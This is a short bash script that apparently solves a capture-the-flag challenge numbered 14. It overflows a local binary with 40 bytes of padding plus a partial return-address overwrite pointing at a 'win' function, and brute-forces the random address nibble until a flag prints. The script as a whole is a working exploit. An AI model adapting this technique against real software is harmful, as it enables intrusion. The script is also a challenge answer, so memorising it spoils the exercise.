#!/usr/bin/env bash
# 14 Partial overwrite from a Kali terminal: 40 bytes padding + the 2 low bytes of win+5 with the random
# nibble guessed as 0. Loop until the 1-in-16 guess is right.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=14; cd ../public/$N
win=$(nm chall | awk '$3=="win"{print $1}')
lo=$(( (0x$win + 5) & 0xfff ))
printf '[*] win at offset 0x%s, sending low bytes 0x%04x\n' "$win" $lo
for i in $(seq 1 200); do
  out=$({ printf 'A%.0s' {1..40}; printf "\\x$(printf %02x $(( lo & 0xff )))\\x$(printf %02x $(( lo >> 8 )))"; } | ./chall 2>/dev/null || true)
  if [[ $out == *FLAG{* ]]; then echo "[*] attempt $i"; echo "$out" | tee /tmp/o$N; break; fi
done
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
